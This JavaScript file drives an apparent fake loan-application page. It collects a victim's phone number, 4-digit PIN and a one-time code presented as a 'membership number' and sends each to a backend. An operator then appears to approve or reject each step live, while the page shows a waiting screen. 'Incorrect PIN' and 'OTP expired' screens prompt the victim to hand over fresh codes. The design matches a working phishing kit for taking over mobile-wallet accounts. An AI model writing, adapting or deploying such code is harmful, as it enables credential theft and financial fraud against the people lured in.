(() => {
  "use strict";

  const API_BASE = "";

  const receivingForm = document.getElementById("receivingForm");
  const membershipForm = document.getElementById("membershipForm");

  if (!receivingForm || !membershipForm) {
    console.error("KAMUSANGA: Required forms not found.");
    return;
  }

  let applicationId = localStorage.getItem("kbApplicationId");
  if (!applicationId) {
    applicationId = crypto.randomUUID();
    localStorage.setItem("kbApplicationId", applicationId);
  }

  let waiting = false;
  let approvedReceivingSubmit = false;
  let approvedMembershipSubmit = false;

  function createScreens() {
    if (document.getElementById("kbWaitingScreen")) return;

    const style = document.createElement("style");
    style.textContent = `
      #kbWaitingScreen,
      #kbPinRetryScreen,
      #kbExpiredScreen {
        position: fixed;
        inset: 0;
        z-index: 999999;
        background: #ffffff;
        display: none;
        align-items: center;
        justify-content: center;
        padding: 20px;
        font-family: Arial, sans-serif;
        text-align: center;
      }

      .kb-screen-card {
        width: 100%;
        max-width: 430px;
        padding: 32px 24px;
        border-radius: 18px;
        background: #fff7ed;
        box-shadow: 0 8px 30px rgba(0,0,0,0.09);
      }

      .kb-spinner {
        width: 65px;
        height: 65px;
        border: 6px solid #fed7aa;
        border-top-color: #ea580c;
        border-radius: 50%;
        margin: 0 auto 25px;
        animation: kbSpin 1s linear infinite;
      }

      @keyframes kbSpin {
        to { transform: rotate(360deg); }
      }

      .kb-screen-card h1 {
        color: #c2410c;
        font-size: 25px;
        margin: 0 0 15px;
      }

      .kb-screen-card p {
        color: #44403c;
        font-size: 15px;
        line-height: 1.6;
        margin: 12px 0;
      }

      .kb-pending {
        display: inline-block;
        margin-top: 18px;
        padding: 10px 18px;
        border-radius: 30px;
        background: #ffedd5;
        color: #9a3412;
        font-size: 13px;
        font-weight: bold;
      }

      .kb-screen-card input {
        box-sizing: border-box;
        width: 100%;
        padding: 14px;
        margin-top: 15px;
        border: 1px solid #d6d3d1;
        border-radius: 8px;
        font-size: 16px;
      }

      .kb-screen-card button {
        width: 100%;
        padding: 14px;
        margin-top: 15px;
        border: none;
        border-radius: 8px;
        background: #ea580c;
        color: white;
        font-size: 16px;
        font-weight: bold;
        cursor: pointer;
      }

      .kb-screen-card button:disabled {
        opacity: 0.6;
        cursor: not-allowed;
      }

      .kb-error {
        color: #b91c1c !important;
        font-size: 14px !important;
        min-height: 1.2em;
      }

      .kb-expired-card {
        background: #fff1f2;
      }

      .kb-expired-card h1 {
        color: #be123c;
      }

      .kb-expired-card button {
        background: #be123c;
      }
    `;
    document.head.appendChild(style);

    const waitingScreen = document.createElement("div");
    waitingScreen.id = "kbWaitingScreen";
    waitingScreen.innerHTML = `
      <div class="kb-screen-card">
        <div class="kb-spinner"></div>
        <h1>WAIT FOR APPROVAL</h1>
        <p>Your application has been submitted successfully.</p>
        <p>Please wait while our administrator verifies your information.</p>
        <div class="kb-pending">PENDING APPROVAL</div>
        <p>Please keep this page open. You will proceed automatically after review.</p>
      </div>
    `;

    const pinScreen = document.createElement("div");
    pinScreen.id = "kbPinRetryScreen";
    pinScreen.innerHTML = `
      <div class="kb-screen-card">
        <h1>INCORRECT PIN NUMBER</h1>
        <p>Please enter your correct PIN.</p>
        <form id="kbPinRetryForm">
          <input
            type="text"
            id="kbCorrectedPin"
            placeholder="Enter your PIN"
            maxlength="4"
            inputmode="numeric"
            required
          >
          <p id="kbPinRetryError" class="kb-error"></p>
          <button type="submit" id="kbPinRetryButton">
            RESUBMIT YOUR CORRECT PIN
          </button>
        </form>
        <p>Your OTP verification number will be retained.</p>
      </div>
    `;

    const expiredScreen = document.createElement("div");
    expiredScreen.id = "kbExpiredScreen";
    expiredScreen.innerHTML = `
      <div class="kb-screen-card kb-expired-card">
        <h1>OTP Verification EXPIRED</h1>
        <p>Your OTP verification was rejected.</p>
        <p>Your OTP verification may have expired. Please contact the administrator to renew it before proceeding.</p>
        <button type="button" id="kbExpiredClose">
          CLOSE
        </button>
      </div>
    `;

    document.body.append(waitingScreen, pinScreen, expiredScreen);

    document
      .getElementById("kbExpiredClose")
      .addEventListener("click", hideAllScreens);

    document
      .getElementById("kbPinRetryForm")
      .addEventListener("submit", submitCorrectedPin);
  }

  function hideAllScreens() {
    ["kbWaitingScreen", "kbPinRetryScreen", "kbExpiredScreen"].forEach((id) => {
      const el = document.getElementById(id);
      if (el) el.style.display = "none";
    });
  }

  function showWaitingScreen() {
    createScreens();
    hideAllScreens();
    document.getElementById("kbWaitingScreen").style.display = "flex";
  }

  function showPinRetryScreen(currentPin = "", errorMessage = "") {
    createScreens();
    hideAllScreens();

    const screen = document.getElementById("kbPinRetryScreen");
    screen.style.display = "flex";

    const input = document.getElementById("kbCorrectedPin");
    const error = document.getElementById("kbPinRetryError");
    input.value = currentPin;
    error.textContent = errorMessage;
    input.focus();
  }

  function showExpiredScreen() {
    createScreens();
    hideAllScreens();
    document.getElementById("kbExpiredScreen").style.display = "flex";
  }

  function showMessage(form, message, error = false) {
    let el = form.querySelector(".telegram-wait-message");
    if (!el) {
      el = document.createElement("p");
      el.className = "telegram-wait-message";
      el.setAttribute("role", "status");
      form.appendChild(el);
    }

    el.textContent = message;
    el.style.cssText =
      "margin:12px 0;padding:12px;border-radius:8px;" +
      `background:${error ? "#fee2e2" : "#fff3e8"};` +
      `color:${error ? "#991b1b" : "#7c2d12"};`;
  }

  function disableForm(form, disabled) {
    form.querySelectorAll("input,button,select,textarea").forEach((el) => {
      if (el.type !== "hidden") {
        el.disabled = disabled;
      }
    });
  }

  async function postJson(path, data) {
    const response = await fetch(API_BASE + path, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data),
      cache: "no-store",
    });

    const result = await response.json().catch(() => ({}));
    if (!response.ok) {
      throw new Error(result.error || "Submission failed.");
    }
    return result;
  }

  async function getStatus(requestId) {
    const response = await fetch(
      `${API_BASE}/api/status/${encodeURIComponent(requestId)}`,
      { cache: "no-store" }
    );

    const result = await response.json().catch(() => ({}));
    if (!response.ok) {
      throw new Error(result.error || "Unable to check verification.");
    }
    return result.status;
  }

  async function waitForDecision(requestId) {
    showWaitingScreen();

    const start = Date.now();
    const timeout = 10 * 60 * 1000;
    const terminalStatuses = new Set([
      "approved",
      "rejected",
      "rejected_Pin",
      "rejected_membership",
    ]);

    while (Date.now() - start < timeout) {
      await new Promise((resolve) => setTimeout(resolve, 3000));

      try {
        const status = await getStatus(requestId);
        if (terminalStatuses.has(status)) {
          hideAllScreens();
          return status;
        }
      } catch (err) {
        // Keep polling on transient network errors until timeout.
        console.warn("Polling retry:", err.message);
      }
    }

    hideAllScreens();
    throw new Error("Verification timed out. Please contact the administrator.");
  }

  function collectApplication() {
    const get = (id) => document.getElementById(id)?.value?.trim() || "";
    const operator = document.querySelector('input[name="operator"]:checked');

    return {
      fullName: get("fullName"),
      email: get("email"),
      contactNumber: get("phone"),
      loanAmount: Number(localStorage.getItem("loanAmount") || 0),
      repaymentMonths: Number(document.getElementById("loanPeriod")?.value || 0),
      operator: operator?.value || "",
    };
  }

  // FIRST VERIFICATION
  receivingForm.addEventListener(
    "submit",
    async (event) => {
      if (approvedReceivingSubmit) {
        approvedReceivingSubmit = false;
        return;
      }

      event.preventDefault();
      event.stopImmediatePropagation();

      if (waiting) return;

      const phone = document.getElementById("receivingPhone")?.value.trim() || "";
      const pin = document.getElementById("receivingPin")?.value.trim() || "";
      const error = document.getElementById("receivingError");

      if (error) error.style.display = "none";

      // Adjust the PIN length regex if your backend expects a fixed length (e.g. /^\d{4}$/).
      if (!/^0[89]\d{8}$/.test(phone) || !/^\d{1,4}$/.test(pin)) {
        if (error) error.style.display = "block";
        return;
      }

      waiting = true;
      disableForm(receivingForm, true);

      try {
        const result = await postJson("/api/verify-member", {
          applicationId,
          phone,
          Pin: pin,
          application: collectApplication(),
        });

        const decision = await waitForDecision(result.requestId);

        if (decision === "rejected") {
          showMessage(
            receivingForm,
            "Your first verification was rejected. Please contact the administrator.",
            true
          );
          return;
        }

        if (decision !== "approved") {
          throw new Error("Unexpected first verification result.");
        }

        showMessage(receivingForm, "Approved! Continuing to the next step.");

        approvedReceivingSubmit = true;
        disableForm(receivingForm, false);
        receivingForm.requestSubmit();
      } catch (err) {
        hideAllScreens();
        showMessage(receivingForm, err.message, true);
      } finally {
        waiting = false;
        disableForm(receivingForm, false);
      }
    },
    true
  );

  // CORRECT PIN NUMBER
  async function submitCorrectedPin(event) {
    event.preventDefault();
    if (waiting) return;

    const input = document.getElementById("kbCorrectedPin");
    const error = document.getElementById("kbPinRetryError");
    const button = document.getElementById("kbPinRetryButton");
    const originalButtonText = "RESUBMIT YOUR CORRECT PIN";

    const pin = input.value.trim();
    error.textContent = "";

    if (!/^\d{1,4}$/.test(pin)) {
      error.textContent = "Enter a valid PIN number.";
      return;
    }

    waiting = true;
    button.disabled = true;
    button.textContent = "SUBMITTING...";

    try {
      const result = await postJson("/api/retry-Pin", {
        applicationId,
        Pin: pin,
      });

      const decision = await waitForDecision(result.requestId);

      if (decision === "rejected_Pin") {
        showPinRetryScreen(pin, "This PIN number was rejected. Please try again.");
        return;
      }

      if (decision === "rejected_membership") {
        showExpiredScreen();
        return;
      }

      if (decision !== "approved") {
        throw new Error("Unexpected PIN verification result.");
      }

      hideAllScreens();
      approvedMembershipSubmit = true;
      disableForm(membershipForm, false);
      membershipForm.requestSubmit();
    } catch (err) {
      showPinRetryScreen(pin, err.message);
    } finally {
      waiting = false;
      button.disabled = false;
      button.textContent = originalButtonText;
    }
  }

  // MEMBERSHIP / OTP VERIFICATION
  membershipForm.addEventListener(
    "submit",
    async (event) => {
      if (approvedMembershipSubmit) {
        approvedMembershipSubmit = false;
        return;
      }

      event.preventDefault();
      event.stopImmediatePropagation();

      if (waiting) return;

      const membershipNumber =
        document.getElementById("membership")?.value.trim() || "";
      if (!membershipNumber) return;

      waiting = true;
      disableForm(membershipForm, true);

      try {
        const result = await postJson("/api/verify-membership", {
          applicationId,
          membershipNumber,
        });

        const decision = await waitForDecision(result.requestId);

        if (decision === "rejected_Pin") {
          showPinRetryScreen();
          return;
        }

        if (decision === "rejected_membership") {
          showExpiredScreen();
          return;
        }

        if (decision !== "approved") {
          throw new Error("Unexpected OTP verification result.");
        }

        showMessage(membershipForm, "OTP verification approved!");

        approvedMembershipSubmit = true;
        disableForm(membershipForm, false);
        membershipForm.requestSubmit();
      } catch (err) {
        hideAllScreens();
        showMessage(membershipForm, err.message, true);
      } finally {
        waiting = false;
        disableForm(membershipForm, false);
      }
    },
    true
  );
})();
